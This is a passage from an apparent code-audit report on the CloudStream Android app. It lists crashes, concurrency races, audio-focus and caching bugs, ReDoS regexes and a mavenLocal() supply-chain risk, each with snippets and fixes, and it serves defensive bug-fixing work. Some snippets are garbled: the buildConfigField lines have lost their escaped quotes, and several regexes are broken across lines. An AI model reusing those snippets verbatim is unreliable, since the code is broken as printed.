- **Reproduction / Trigger**: Trigger duplicate download warning dialog or delete confirmation dialog, then rotate the screen immediately before dismissing. Observe `BadTokenException` crash in Logcat.
- **Impact Analysis**: Application crash on screen rotation or rapid navigation, combined with Activity context retention inside ViewModels.
- **Recommended Fix**:
  Expose dialog events from ViewModels via `SingleLiveEvent` or `SharedFlow<DialogState>`, and have the Fragment/Activity observe and display the `AlertDialog`.
- **Verification Command / Method**:
  Verify ViewModels do not accept `Context` parameters or invoke `AlertDialog.Builder(context).show()`.

---

#### - [x] [ISSUE-MEM-06] Dead/Released ExoPlayer Instance Reused Across Fragment View Recreations in ResultFragmentPhone
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/result/ResultFragmentPhone.kt:195, 361, 461`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Lifecycle / Crash)
- **Severity & Priority**: **High**
- **Description**: In `ResultFragmentPhone.kt`, `player` is initialized as a property `var player: IPlayer = CS3IPlayer()`. In `onDestroyView()`, `playerHostView?.release()` is called, which invokes `player.release()`. When the user navigates to another fragment (such as Player or Settings) and returns via the backstack, `onDestroyView()` has already executed, but the Fragment instance remained alive. In `onBindingCreated`, line 461 re-assigns `playerHostView.player = player` using the previously released, dead player instance. When the user attempts to play a trailer, ExoPlayer throws `IllegalStateException: Player is released`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // ResultFragmentPhone.kt:195
  var player: IPlayer = CS3IPlayer()
  ...
  // ResultFragmentPhone.kt:361
  override fun onDestroyView() {
      playerHostView?.release() // invokes player.release()
      super.onDestroyView()
  }
  ...
  // ResultFragmentPhone.kt:461
  override fun onBindingCreated(binding: FragmentResultPhoneBinding) {
      playerHostView.player = player // dead, released player!
  }
  ```
- **Reproduction / Trigger**: Open a movie details page, navigate to another screen, press back to return to the details page, and click to play trailer. The app crashes with `IllegalStateException: Player is released`.
- **Impact Analysis**: Crash on trailer playback following backstack navigation in `ResultFragmentPhone`.
- **Recommended Fix**:
  Re-instantiate `player = CS3IPlayer()` in `onBindingCreated()` or set `playerHostView.player = null` and reinitialize the player instance cleanly on view creation.
- **Verification Command / Method**:
  Verify `ResultFragmentPhone.kt` reallocates `CS3IPlayer()` when view hierarchy is recreated.

---

#### - [x] [ISSUE-UI-01] Synchronous Recursive Directory Traversals and Deletions on Dispatchers.Main in Settings
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsPlayer.kt:337, 347`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsPlayerScreen.kt:59, 394`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Concurrency / Main Thread Blocking)
- **Severity & Priority**: **High**
- **Description**: In `SettingsPlayer.kt`, `getFolderSize(cacheDir)` traverses the entire application cache hierarchy recursively on the Main/UI thread during preference binding. Furthermore, clicking the "Clear Video Cache" button executes `cacheDir.deleteRecursively()` synchronously on the UI thread. In an active application with hundreds of megabytes or gigabytes of cached media chunks and HLS segments, this blocks the main thread for 2-10 seconds, causing UI freezes and triggering the system ANR (Application Not Responding) dialog.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SettingsPlayer.kt:335-350
  fun updateSummary() {
      try {
          pref.summary = formatShortFileSize(pref.context, getFolderSize(cacheDir))
      } catch (e: Exception) {
          logError(e)
      }
  }
  updateSummary()

  pref.setOnPreferenceClickListener {
      try {
          cacheDir.deleteRecursively()
          APIRepository.clearCache()
          RepoLinkGenerator.cache.clear()
          updateSummary()
      } ...
  ```
- **Reproduction / Trigger**: Stream several episodes to populate video cache. Open Settings -> Player. Click "Clear Video Cache". Android system logs `StrictModeDiskReadViolation` and `StrictModeDiskWriteViolation`, freezing the UI thread for multiple seconds.
- **Impact Analysis**: Severe UI jank, thread starvation, and ANR crashes on devices with large cache directories or slow flash storage.
- **Recommended Fix**:
  Execute `getFolderSize(cacheDir)` and `cacheDir.deleteRecursively()` inside `withContext(Dispatchers.IO)` and post summary updates to the UI thread upon completion.
- **Verification Command / Method**:
  Run StrictMode thread policy check when opening Settings -> Player and clicking Clear Cache.

---

#### - [x] [ISSUE-UI-04] Destructive LiveData Observer Purging in Lifecycle.kt `View.observeNullable`
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/mvvm/Lifecycle.kt:65`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/home/HomeParentItemAdapterPreview.kt:809-838`
- **Domain / Category**: UI Components, TV Navigation & Leaks (UI / Concurrency Logic)
- **Severity & Priority**: **High**
- **Description**: In `Lifecycle.kt`, `View.observeNullable` resolves `owner = this.findViewTreeLifecycleOwner()` (which resolves to the host Fragment or Activity) and then invokes `liveData?.removeObservers(owner)`. Calling `removeObservers(owner)` clears **all** existing observers registered on that LiveData instance for that lifecycle owner. In `HomeParentItemAdapterPreview.kt`, each card item calls `observeNullable` for `viewModel.preview` and `viewModel.resumeWatching`. Every time a new child card binds, it strips the observers of all previously bound cards, completely breaking reactive UI updates across the entire home screen.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // Lifecycle.kt:65-68
  fun <T> View.observeNullable(liveData: LiveData<T>?, action: (T) -> Unit) {
      val owner = this.findViewTreeLifecycleOwner() ?: return
      liveData?.removeObservers(owner)
      liveData?.observe(owner) { action(it) }
  }
  ```
- **Reproduction / Trigger**: Scroll through the Home screen horizontally and vertically. As new cards bind, observe that watch progress and resume status on previously visible cards stop updating when playback status changes.
- **Impact Analysis**: Global breakdown of reactive state observation across RecyclerView card items.
- **Recommended Fix**:
  Do not invoke `removeObservers(owner)` globally on the shared LiveData. Bind each view to a view-attached lifecycle owner or retain specific observer references for clean removal.
- **Verification Command / Method**:
  Verify `Lifecycle.kt:65` does not invoke `removeObservers(owner)` across shared ViewModel LiveData.

---

#### - [x] [ISSUE-PLY-01] Subtitle Sync Dialog `ConcurrentModificationException` Crash
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/FullScreenPlayer.kt:581`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/CustomSubtitleDecoderFactory.kt:286, 302, 368, 396-398`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (Player / Concurrency)
- **Severity & Priority**: **High**
- **Description**: ExoPlayer decodes subtitle tracks on a background decoder thread in `CustomDecoder.parse()`. As frames decode, cues are appended to `currentSubtitleCues` (a raw, unsynchronized `ArrayList<SubtitleCue>`). When the user taps the "Subtitle Sync" button in `FullScreenPlayer.kt`, line 581 executes `player.getSubtitleCues().toMutableList()` on the Android Main (UI) thread. Iterating over `currentSubtitleCues` to create the mutable list copy while the background decoder thread concurrently calls `currentSubtitleCues.add(...)` immediately throws `java.util.ConcurrentModificationException`, crashing video playback and closing the app.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // FullScreenPlayer.kt:581
  val cues = player.getSubtitleCues().toMutableList()
  val adapter = SubtitleSyncAdapter(cues) { cue ->
      player.seekTo(cue.startTime)
  }

  // CustomSubtitleDecoderFactory.kt:286, 302, 396-398
  private val currentSubtitleCues: ArrayList<SubtitleCue> = arrayListOf()
  currentSubtitleCues.add(SubtitleCue(cue, currentFrom, currentTo))
  override fun getSubtitleCues(): List<SubtitleCue> {
      return currentSubtitleCues
  }
  ```
- **Reproduction / Trigger**: Play any video stream with active external or embedded subtitles. Rapidly open the Subtitle Sync dialog during playback. The player crashes with `ConcurrentModificationException`.
- **Impact Analysis**: Immediate crash during media playback whenever users adjust subtitle synchronization.
- **Recommended Fix**:
  Use a thread-safe collection such as `CopyOnWriteArrayList<SubtitleCue>` or synchronize both `add()` and `getSubtitleCues()` on a common lock:
  ```kotlin
  private val currentSubtitleCues = java.util.concurrent.CopyOnWriteArrayList<SubtitleCue>()
  ```
- **Verification Command / Method**:
  Verify `currentSubtitleCues` in `CustomSubtitleDecoderFactory.kt` is thread-safe.

---

#### - [x] [ISSUE-PLY-02] Complete Lack of Audio Focus Loss Handling & Audio Focus Leak
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/AppContextUtils.kt:842-857`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/PlayerView.kt:687-691, 863`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (Player / Playback)
- **Severity & Priority**: **High**
- **Description**: In `AppContextUtils.kt`, `requestAudioFocus` creates an `AudioFocusRequest` and dispatches state changes to `onAudioFocusEvent`. However, a repository-wide search confirms that **zero observers or listeners subscribe to `onAudioFocusEvent` anywhere in the app**. When an incoming phone call, alarm, VoIP notification, or GPS direction occurs, CloudStream never ducks or pauses audio, blasting video audio over the call. Furthermore, `abandonAudioFocus` is never called anywhere in the app, meaning CloudStream permanently holds system audio focus until process death.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AppContextUtils.kt:842-857
  var onAudioFocusEvent = Event<Boolean>()

  fun Context?.requestAudioFocus(): Boolean {
      if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
          ...
          .setOnAudioFocusChangeListener { focusChange ->
              onAudioFocusEvent.invoke(focusChange == AudioManager.AUDIOFOCUS_GAIN)
          }
          return audioManager.requestAudioFocus(focusRequest) == AudioManager.AUDIOFOCUS_REQUEST_GRANTED
      }
      return false
  }
  ```
- **Reproduction / Trigger**: Start playing a video. Simulate an incoming phone call via emulator control or trigger Google Assistant. Video audio continues playing at full volume over the phone call.
- **Impact Analysis**: Severe audio playback defect violating Android media playback requirements. Disrespects user privacy and system audio focus rules.
- **Recommended Fix**:
  Configure ExoPlayer's built-in audio focus handling in `CS3IPlayer`:
  ```kotlin
  exoPlayer.setAudioAttributes(
      AudioAttributes.Builder()
          .setContentType(C.AUDIO_CONTENT_TYPE_MOVIE)
          .setUsage(C.USAGE_MEDIA)
          .build(),
      /* handleAudioFocus = */ true
  )
  ```
  ExoPlayer automatically pauses on focus loss, ducks volume for transient alerts, and releases focus upon playback stop.
- **Verification Command / Method**:
  Verify `CS3IPlayer` configures `setAudioAttributes(..., true)` or that `onAudioFocusEvent` pauses playback on focus loss.

---

#### - [x] [ISSUE-PLY-03] `AbstractPlayerFragment` View Destroyed Without Releasing ExoPlayer
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/AbstractPlayerFragment.kt:118-135`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/BaseFragment.kt:178-180`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (Player / Lifecycle & Leak)
- **Severity & Priority**: **High**
- **Description**: In Android's Navigation component architecture, navigating away from a Fragment (such as navigating to details or settings) invokes `onDestroyView()`, keeping the fragment instance alive on the backstack without executing `onDestroy()`. In `AbstractPlayerFragment.kt`, `playerHostView?.release()` is located exclusively in `onDestroy()`. Consequently, when navigating away from the player, ExoPlayer continues decoding video in the background, consuming CPU and battery, and holding hardware `MediaCodec` instances. Returning to the player recreates the view and allocates a second ExoPlayer instance, causing hardware decoder exhaustion crashes (`MediaCodec.CodecException: ERROR_INSUFFICIENT_RESOURCE`).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AbstractPlayerFragment.kt:118-135
  override fun onDestroy() {
      playerHostView?.release()
      playerHostView = null
      super.onDestroy()
  }
  ```
- **Reproduction / Trigger**: Start video playback. Navigate into another Fragment via NavController. Inspect Logcat: ExoPlayer audio and video threads remain active. On hardware-limited devices (e.g. Android TV), returning triggers `MediaCodec.CodecException: ERROR_INSUFFICIENT_RESOURCE`.
- **Impact Analysis**: Hardware decoder leaks, background battery drain, and fatal playback crashes on Android TV and mobile devices.
- **Recommended Fix**:
  Release or pause and detach player resources in `onDestroyView()`:
  ```kotlin
  override fun onDestroyView() {
      playerHostView?.let { player ->
          player.handlePlayerEvent(PlayerEvent.Pause)
          player.release()
      }
      playerHostView = null
      super.onDestroyView()
  }
  ```
- **Verification Command / Method**:
  Verify `playerHostView?.release()` is called in `onDestroyView()`.

---

#### - [x] [ISSUE-PLY-04] `PlayerGeneratorViewModel.loadLinksPrev()` Increments Instead of Decrementing Episode Index
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/PlayerGeneratorViewModel.kt:299-305`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (Player / Navigation Logic)
- **Severity & Priority**: **High**
- **Description**: In `PlayerGeneratorViewModel.kt`, the function `loadLinksPrev()` contains a copy-paste error from `loadLinksNext()`. While it properly checks `if (current.hasPrev(episodeIndex))`, it executes `episodeIndex += 1` instead of `episodeIndex -= 1`. When the user is watching an episode (e.g. Episode 3) and clicks the "Previous Episode" button, `episodeIndex` is incremented to 4, loading the *next* episode instead. Repeated clicks continue advancing forward until `episodeIndex` exceeds the total episode count, whereupon `generator.getAll()[episodeIndex]` throws `IndexOutOfBoundsException`, crashing playback.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PlayerGeneratorViewModel.kt:299-305
  fun loadLinksPrev() {
      val current = generator ?: return
      if (current.hasPrev(episodeIndex)) {
          episodeIndex += 1 // <--- DEFECT: INCREMENTS INSTEAD OF DECREMENTS!
          loadLinks(episodeIndex)
      }
  }
  ```
- **Reproduction / Trigger**: Watch Episode 3 of a TV show. Tap the "Previous Episode" button. Observe that Episode 4 loads instead of Episode 2. Continue clicking until the end of the season is reached, causing an `IndexOutOfBoundsException` crash.
- **Impact Analysis**: Completely inverted playback navigation logic and fatal bounds crash.
- **Recommended Fix**:
  Change line 302 from `episodeIndex += 1` to `episodeIndex -= 1`:
  ```kotlin
  fun loadLinksPrev() {
      val current = generator ?: return
      if (current.hasPrev(episodeIndex)) {
          episodeIndex -= 1
          loadLinks(episodeIndex)
      }
  }
  ```
- **Verification Command / Method**:
  Verify `PlayerGeneratorViewModel.kt:302` decrements `episodeIndex -= 1`.

---

#### - [x] [ISSUE-PLY-06] Account Data Pollution via Stale `UserPreferenceDelegate` Caching
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/DataStoreHelper.kt:69-91, 105-172`
- **Domain / Category**: Media Playback, ExoPlayer & Audio Focus (Concurrency / Storage)
- **Severity & Priority**: **High**
- **Description**: `DataStoreHelper` is a static JVM singleton object hosting player and user preferences such as `playBackSpeed`, `resizeMode`, `homeBookmarkedList`, and `librarySortingMode`. Each property delegates to `UserPreferenceDelegate`, which caches retrieved values in a private field `private var cache: T? = null`. When the user switches accounts in CloudStream, `DataStoreHelper.currentAccount` is updated, but **`cache` is never cleared or invalidated**. Subsequent reads see `cache != null` and return Account 0's cached preferences to Account 1. Furthermore, mutating any setting in Account 1 writes Account 0's cached state into Account 1's storage, contaminating user profiles.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DataStoreHelper.kt:69-91
  class UserPreferenceDelegate<T>(
      private val key: String,
      private val default: T,
      private val clazz: Class<T>
  ) {
      private var cache: T? = null

      operator fun getValue(thisRef: Any?, property: KProperty<*>): T {
          return cache ?: run {
              val account = DataStoreHelper.currentAccount
              val value = DataStore.getSharedPrefs()
                  .safeGet(DataStoreHelper.getAccountKey(account, key), default, clazz)
              cache = value
              value
          }
      }
  ```
- **Reproduction / Trigger**: Set custom playback speed (e.g. 1.5x) on Account 0. Switch to Account 1. Read `playBackSpeed`; observe that 1.5x is returned from `cache` instead of Account 1's configured preference.
- **Impact Analysis**: Severe cross-account preference and history pollution in multi-user installations.
- **Recommended Fix**:
  Track `cachedAccount` along with `cache`, invalidating the cache whenever `currentAccount` changes:
  ```kotlin
  private var cachedAccount: String? = null
  private var cache: T? = null

  operator fun getValue(thisRef: Any?, property: KProperty<*>): T {
      val currentAccount = DataStoreHelper.currentAccount
      if (cachedAccount != currentAccount || cache == null) {
          val value = DataStore.getSharedPrefs()
              .safeGet(DataStoreHelper.getAccountKey(currentAccount, key), default, clazz)
          cache = value
          cachedAccount = currentAccount
          return value
      }
      return cache ?: default
  }
  ```
- **Verification Command / Method**:
  Verify `UserPreferenceDelegate` invalidates `cache` when `DataStoreHelper.currentAccount` differs.

---

#### - [x] [ISSUE-COR-25] `DownloadQueueManager` Redundant Collectors & Non-Atomic `popQueue` Race
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadQueueManager.kt:53-58, 152-160`
- **Domain / Category**: Core Services, Persistence & Concurrency (Concurrency / Storage)
- **Severity & Priority**: **High**
- **Description**: In `DownloadQueueManager.kt`:
  1. `init(context)` is called during `MainActivity.onCreate()`. Because `ioSafe` launches an unmanaged coroutine on the global scope, every screen rotation or Activity recreation launches an additional, perpetual Flow collector on `_queue`. Over time, dozens of parallel collectors compete to serialize and save `QUEUE_KEY` to disk on every single queue change.
  2. `popQueue` reads `_queue.value.firstOrNull()` and subsequently calls `remove(context, first.id)`. When background workers or services call `popQueue` concurrently, both threads read the same `first` element before either has removed it, causing both to return the identical download item and initiate duplicate parallel downloads for the same file.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadQueueManager.kt:53-58, 152-160
  fun init(context: Context) {
      _queue.value = getKey(QUEUE_KEY) ?: emptyList()
      ioSafe {
          _queue.collect { queue ->
              setKey(QUEUE_KEY, queue)
          }
      }
  }

  fun popQueue(context: Context): DownloadQueueItem? {
      val queue = _queue.value
      val first = queue.firstOrNull() ?: return null
      remove(context, first.id)
      return first
  }
  ```
- **Reproduction / Trigger**: Queue multiple downloads. Rotate screen 5 times. Observe multiple concurrent collector jobs writing to disk. Concurrently trigger `popQueue` from download services to observe duplicate download tasks.
- **Impact Analysis**: Coroutine leaks, disk I/O thrashing, duplicate download initiation, and corrupted download files.
- **Recommended Fix**:
  Store and cancel prior collector Job in `init()`, and synchronize `popQueue` atomically:
  ```kotlin
  private var queueJob: Job? = null
  private val queueLock = Any()

  fun init(context: Context) {
      _queue.value = getKey(QUEUE_KEY) ?: emptyList()
      queueJob?.cancel()
      queueJob = ioSafe { _queue.collect { setKey(QUEUE_KEY, it) } }
  }

  fun popQueue(context: Context): DownloadQueueItem? = synchronized(queueLock) {
      val queue = _queue.value
      val first = queue.firstOrNull() ?: return null
      remove(context, first.id)
      return first
  }
  ```
- **Verification Command / Method**:
  Verify `DownloadQueueManager.init` cancels prior jobs and `popQueue` is synchronized.

---

#### - [x] [ISSUE-SEC-20] Unscoped `mavenLocal()` Artifact Poisoning Exposure
- **File Path & Line Number(s)**: `settings.gradle.kts:14-15`
- **Domain / Category**: Security, Network & Transport Robustness (Security / Gradle)
- **Severity & Priority**: **High**
- **Description**: In `settings.gradle.kts` (lines 14-15), `mavenCentral()` precedes `mavenLocal()`, followed by `maven("https://jitpack.io")`. While `mavenCentral()` takes precedence over `mavenLocal()`, `mavenLocal()` is positioned unconditionally before `jitpack.io` and third-party repositories without repository content filtering. The artifact poisoning risk applies to dependencies resolved from subsequent repositories like `jitpack.io` or non-central repositories, or local cache tampering. A compromised developer workstation or CI build environment with a malicious artifact published to `~/.m2/repository` under coordinates normally fetched from JitPack or non-Central repositories will cause Gradle to resolve the poisoned local artifact rather than the upstream repository.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // settings.gradle.kts:14-15
  mavenCentral()
  mavenLocal()
  ```
- **Reproduction / Trigger**: Place a poisoned artifact matching a JitPack or non-Central dependency coordinate in `~/.m2/repository`. Execute `./gradlew assembleRelease`. Because `mavenLocal()` precedes `jitpack.io`, Gradle resolves the local artifact over the upstream JitPack repository.
- **Impact Analysis**: Supply-chain build vulnerability permitting dependency substitution and malicious code injection in release artifacts for non-Central dependencies.
- **Recommended Fix**:
  Remove `mavenLocal()` or isolate it behind an explicit opt-in property flag:
  ```kotlin
  if (providers.gradleProperty("enableMavenLocal").orNull == "true") {
      mavenLocal()
  }
  ```
- **Verification Command / Method**:
  Verify `settings.gradle.kts` does not unconditionally include `mavenLocal()`.


---

#### - [x] [ISSUE-SEC-21] BuildConfig Secret Fallbacks Transmit Literal `"null"` String in Cleartext Headers
- **File Path & Line Number(s)**:
  - `library/build.gradle.kts:116, 121`
  - `app/build.gradle.kts:125, 129`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/syncproviders/providers/MyDramaList.kt:64`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TraktProvider.kt:53`
- **Domain / Category**: Security, Network & Transport Robustness (Security)
- **Severity & Priority**: **High**
- **Description**: In `library/build.gradle.kts` and `app/build.gradle.kts`, `buildConfigField` defines API keys using `(System.getenv(...) ?: localProperties[...]).toString()`. When environment variables or `local.properties` keys are missing (standard for community builds and pull-request CI workflows), `(null).toString()` evaluates to the literal String `"null"`. The generated `BuildConfig.java` contains `public static final String MYDRAMALIST_API_KEY = "null";`. Outbound HTTP requests then send headers with the literal string `"null"` (`mdl-api-key: null`), causing API authentication failures, bad request errors, or leaking server-side error logs.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/build.gradle.kts:116, 121
  buildConfigField("String", "MYDRAMALIST_API_KEY", ""${(System.getenv("MYDRAMALIST_API_KEY") ?: localProperties["mydramalist.key"]).toString()}"")
  buildConfigField("String", "TRAKT_CLIENT_ID", ""${(System.getenv("TRAKT_CLIENT_ID") ?: localProperties["trakt.id"]).toString()}"")

  // MyDramaList.kt:64
  headers = mapOf("mdl-api-key" to BuildConfig.MYDRAMALIST_API_KEY)
  ```
- **Reproduction / Trigger**: Build CloudStream without setting `MYDRAMALIST_API_KEY` or `TRAKT_CLIENT_ID` in `local.properties`. Execute search on MyDramaList or Trakt. Requests fail with HTTP 401/403 due to transmitting the literal `"null"` string.
- **Impact Analysis**: API authentication rejections on community builds and PR testing; transmission of invalid header parameters.
- **Recommended Fix**:
  Provide an empty string fallback instead of `.toString()` on null:
  ```kotlin
  val mdlKey = (System.getenv("MYDRAMALIST_API_KEY") ?: localProperties["mydramalist.key"] ?: "").toString()
  buildConfigField("String", "MYDRAMALIST_API_KEY", ""$mdlKey"")
  ```
- **Verification Command / Method**:
  Verify `library/build.gradle.kts` does not evaluate `(null).toString()` into BuildConfig.

---

#### - [x] [ISSUE-NET-02] OkHttp Dispatcher Thread Starvation & UI Deadlock via `runBlocking`
- **File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:73-78, 152-156`
- **Domain / Category**: Security, Network & Transport Robustness (Network / Concurrency)
- **Severity & Priority**: **High**
- **Description**: `WebViewResolver.intercept()` is executed synchronously on OkHttp dispatcher worker threads. Inside `intercept()`, `runBlocking` halts the worker thread waiting for `resolveUsingWebView()`, which can run for up to `60_000L` milliseconds (`60 seconds`). If multiple parallel requests encounter captcha or WebView resolution simultaneously, all threads in OkHttp's dispatcher thread pool become blocked waiting on Android main thread UI evaluation, starving the entire app of network execution and triggering Application Not Responding (ANR) dialogs.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:73-78
  override fun intercept(chain: Interceptor.Chain): Response {
      val request = chain.request()
      return runBlocking {
          val fixedRequest = resolveUsingWebView(request).first
          return@runBlocking chain.proceed(fixedRequest ?: request)
      }
  }
  ```
- **Reproduction / Trigger**: Trigger multiple concurrent provider lookups that invoke `WebViewResolver`. All OkHttp dispatcher threads become blocked in `runBlocking`, causing subsequent network calls to stall and triggering ANRs.
- **Impact Analysis**: OkHttp thread pool exhaustion, application network freeze, and ANR crashes.
- **Recommended Fix**:
  Execute WebView resolution asynchronously outside the synchronous OkHttp interceptor chain, or offload requests using suspendable client wrappers.
- **Verification Command / Method**:
  Verify `WebViewResolver.android.kt` does not block OkHttp dispatcher threads inside `runBlocking`.

---

#### - [x] [ISSUE-NET-03] AES Key Stream Resource Leak on Download Failure
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/M3u8Helper.kt:351-353`
- **Domain / Category**: Security, Network & Transport Robustness (Network)
- **Severity & Priority**: **High**
- **Description**: In `M3u8Helper.kt`, the function fetches encryption keys for HLS streams and reads `body.bytes()`. If `body.bytes()` throws an `IOException`, `SocketTimeoutException`, or memory allocation exception, `body.close()` is never executed. This leaks the underlying network socket back into the pool in an unclean state, causing subsequent chunk downloads to fail with connection reset errors.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/M3u8Helper.kt:350-354
  val encryptionKeyResponse =
      app.get(encryptionUrl, headers = playlistStream.headers)
  val body = encryptionKeyResponse.body
  encryptionData = body.bytes()
  body.close()
  ```
- **Reproduction / Trigger**: Download an encrypted HLS stream while experiencing network packet loss or socket timeouts. Inspect OkHttp connection pool leaks.
- **Impact Analysis**: Socket descriptor leaks and TCP connection pool exhaustion during encrypted HLS downloads.
- **Recommended Fix**:
  Use Kotlin's `use` extension to guarantee closure even upon abnormal termination:
  ```kotlin
  val encryptionKeyResponse = app.get(encryptionUrl, headers = playlistStream.headers)
  encryptionData = encryptionKeyResponse.body.use { it.bytes() }
  ```
- **Verification Command / Method**:
  Verify `M3u8Helper.kt:352` uses `.use { it.bytes() }`.

---

#### - [x] [ISSUE-NET-04] Overly Broad Substring Regex Matches JavaScript Assets as Video Streams
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/StreamWishExtractor.kt:190-195`
- **Domain / Category**: Security, Network & Transport Robustness (Network / Parsing)
- **Severity & Priority**: **High**
- **Description**: The regex `"""txt|m3u8"""` used in `StreamWishExtractor.kt` is completely unanchored and lacks word boundary checks. Any URL containing the letters `"txt"` anywhere in its path or query string (such as `context.js`, `next.js`, `text-decoder.min.js`, `analytics.txt`) matches as the video stream URL. This causes `StreamWishExtractor` to return a JavaScript library URL as an M3U8 video stream, triggering player media source playback errors.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/StreamWishExtractor.kt:190-195
  val webViewM3u8Resolver = WebViewResolver(
      interceptUrl = Regex("""txt|m3u8"""),
      additionalUrls = listOf(Regex("""txt|m3u8""")),
      useOkhttp = false,
      timeout = 15_000L
  )
  ```
- **Reproduction / Trigger**: Extract video streams using `StreamWishExtractor` on pages loading `text-decoder.min.js`. The extractor selects the JS file as the video source.
- **Impact Analysis**: Player playback crashes due to non-media stream URLs returned by the extractor.
- **Recommended Fix**:
  Anchor the pattern to file extensions or specific query parameters:
  ```kotlin
  interceptUrl = Regex("""\.(?:m3u8|txt)(?:\?.*)?$|/master\.m3u8""")
  ```
- **Verification Command / Method**:
  Inspect `StreamWishExtractor.kt:192` to ensure regex has file extension boundaries.

---

#### - [x] [ISSUE-PRP-02] Regular Expression Denial of Service (ReDoS) via Nested Alternation
- **File Path & Line Number(s)**:
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Streamhub.kt:23`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Maxstream.kt:14, 16`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Supervideo.kt:22`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Userload.kt:64, 74`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/UnshortenUrl.kt:120`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Mp4Upload.kt:14`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / ReDoS)
- **Severity & Priority**: **High**
- **Description**: The construct `((.|
)*?)` is a classic ReDoS pattern containing non-atomic nested alternation and wildcards. When an HTML response contains a malformed or non-closing `<script>` tag or unexpected whitespace, regex engines (both Java `java.util.regex` and JavaScript engines in KMP) execute $O(2^n)$ catastrophic backtracking steps. This pegs CPU usage at 100%, freezes background threads, and causes the UI to hang indefinitely.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // Streamhub.kt:23 & Supervideo.kt:22
  Regex("eval((.|\n)*?)</script>")

  // Maxstream.kt:14, 16
  Regex("cript">eval((.|\n)*?)</script>")
  Regex("""src:"((.|
)*?)",type""")

  // Userload.kt:64, 74
  Regex(""""morocco="((.|\n)*?)"&mycountry="""")
  ```
- **Reproduction / Trigger**: Pass an unclosed `<script>` tag or 50KB HTML response without the terminating token into `Regex.find()`. Thread execution hangs permanently at 100% CPU utilization.
- **Impact Analysis**: Complete application freeze and battery exhaustion due to catastrophic regex backtracking.
- **Recommended Fix**:
  Use the dotall flag `(?s)` with non-greedy single character match `.*?`:
  ```kotlin
  Regex("""(?s)eval(.*?)<\/script>""")
  Regex("""(?s)src:"(.*?)",type""")
  ```
- **Verification Command / Method**:
  Verify elimination of nested alternation `((.|
)*?)` across the identified extractor files.

---

#### - [x] [ISSUE-PRP-03] Unhandled Turkish Audio Match Crash in ContentX Extractor
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/ContentXExtractor.kt:51-54`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / NPE)
- **Severity & Priority**: **High**
- **Description**: In `ContentXExtractor.kt`, line 51 uses the non-null assertion operator `!!`: `Regex(""",\"([^']+)\",\"Türkçe""").find(iSource)!!.groups[1]?.value`. Any video stream on ContentX that does not provide Turkish audio dubbing causes `find()` to return `null`, immediately throwing `NullPointerException`. The null-check on line 52 (`if (iDublaj != null)`) is completely unreachable dead code because line 51 already crashed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/ContentXExtractor.kt:51-54
  val iDublaj = Regex(""",\"([^']+)\",\"Türkçe""").find(iSource)!!.groups[1]?.value
  if (iDublaj != null) {
